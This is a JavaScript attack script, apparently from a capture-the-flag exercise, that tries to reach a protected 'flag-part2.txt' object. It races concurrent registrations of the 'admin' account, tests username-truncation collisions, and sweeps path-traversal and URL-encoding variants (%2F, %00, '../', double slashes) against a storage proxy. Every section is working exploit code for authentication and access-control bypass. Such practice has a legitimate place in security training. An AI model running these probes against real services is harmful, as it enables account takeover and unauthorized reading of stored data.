import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const P = `/cos/${B}/flag-part2.txt`;
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 60)])[1];
const J = { 'Content-Type': 'application/json' };
const sidOf = r => (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];

// fetch with retry (server closes sockets under burst)
async function rq(path, opt) {
  for (let i = 0; i < 4; i++) {
    try { return await req(path, opt); }
    catch (e) { await new Promise(r => setTimeout(r, 120 * (i + 1))); }
  }
  return { status: 0, text: '(netfail)', headers: {} };
}

const reg = (u, p) => rq('/api/register', { method: 'POST', headers: J, body: JSON.stringify({ username: u, password: p }) });
const lg = (u, p) => rq('/api/login', { method: 'POST', headers: J, body: JSON.stringify({ username: u, password: p }) });

async function evalSid(sid, tag) {
  if (!sid) return console.log('   (no sid)');
  const m = await rq('/api/me', { sid });
  const c = await rq(P, { sid });
  console.log(`   ${tag} me=${m.status} ${m.text.slice(0, 60)} | cos=${c.status}/${code(c.text)}`);
  return { m, c };
}

console.log('=== A. registration race on "admin" (concurrency 8) ===');
for (let round = 1; round <= 3; round++) {
  const rs = await Promise.all(Array.from({ length: 8 }, () => reg('admin', 'pwn' + round + 'pw')));
  const t = {}; for (const r of rs) t[r.status] = (t[r.status] || 0) + 1;
  console.log(` round ${round}:`, JSON.stringify(t), rs.map(r => r.status).join(','));
  const win = rs.find(r => r.status === 200);
  if (win) { console.log('  WIN body:', win.text); await evalSid(sidOf(win), 'race-winner'); }
  for (const [u, p] of [['admin', 'pwn' + round + 'pw']]) {
    const l = await lg(u, p); console.log(`  login ${u}/${p} -> ${l.status} ${l.text.slice(0, 40)}`);
    if (l.status === 200) await evalSid(sidOf(l), 'race-login');
  }
}

console.log('\n=== B. username length / truncation (does any collapse into "admin"?) ===');
for (const n of [1, 4, 8, 12, 16, 20, 24, 28, 31, 32, 33, 40, 63, 64, 65, 100, 127, 128, 255, 256, 300]) {
  const u = 'admin' + 'a'.repeat(n);
  const r = await reg(u, 'Passw0rd!');
  let extra = '';
  if (r.status === 200) {
    const sid = sidOf(r);
    const m = await rq('/api/me', { sid });
    const c = await rq(P, { sid });
    extra = ` | me=${m.text.slice(0, 48)} cos=${code(c.text)}`;
  }
  console.log(` len=${String(u.length).padEnd(3)} "${u.slice(0, 22)}…"  ${r.status} ${r.text.slice(0, 34)}${extra}`);
}

console.log('\n=== C. normalization sweep: any key form that yields 200? ===');
const forms = [
  'flag-part2.txt', './flag-part2.txt', './/flag-part2.txt', 'flag-part2.txt/.', 'flag-part2.txt/..',
  'flag-part2.txt/../flag-part2.txt', 'a/../flag-part2.txt', 'a/b/../../flag-part2.txt',
  '//flag-part2.txt', '/flag-part2.txt', '///flag-part2.txt',
  'flag-part2.txt%09', 'flag-part2.txt\t', 'flag-part2.txt%0a',
  '%2Fflag-part2.txt', '%2fflag-part2.txt', 'flag-part2%2Etxt%00',
  'FLAG-PART2.txt', 'flag-part2.TXT', 'Flag-part2.Txt',
  'flag-part2.txt%23', 'flag-part2.txt%3F', 'flag-part2.txt#', 'flag-part2.txt?',
];
for (const f of forms) {
  const r = await rq(`/cos/${B}/${f}`);
  const c = code(r.text);
  const mark = r.status === 200 ? '>>> 200 <<<' : (c === 'AccessDenied' ? '403' : String(r.status));
  console.log(` ${mark.padEnd(11)} ${JSON.stringify(f).padEnd(34)} ${c}`);
}

console.log('\n=== D. bucket segment forms (double slash etc.) ===');
for (const p of [`/cos//${B}/flag-part2.txt`, `/cos/${B}//flag-part2.txt`, `/cos///${B}/flag-part2.txt`,
                 `/cos/%2F${B}/flag-part2.txt`, `/cos/${B}%2Fflag-part2.txt`, `/cos/${B}/.//flag-part2.txt`]) {
  const r = await rq(p);
  console.log(` ${String(r.status).padEnd(4)} ${p.padEnd(56)} ${code(r.text)}`);
}
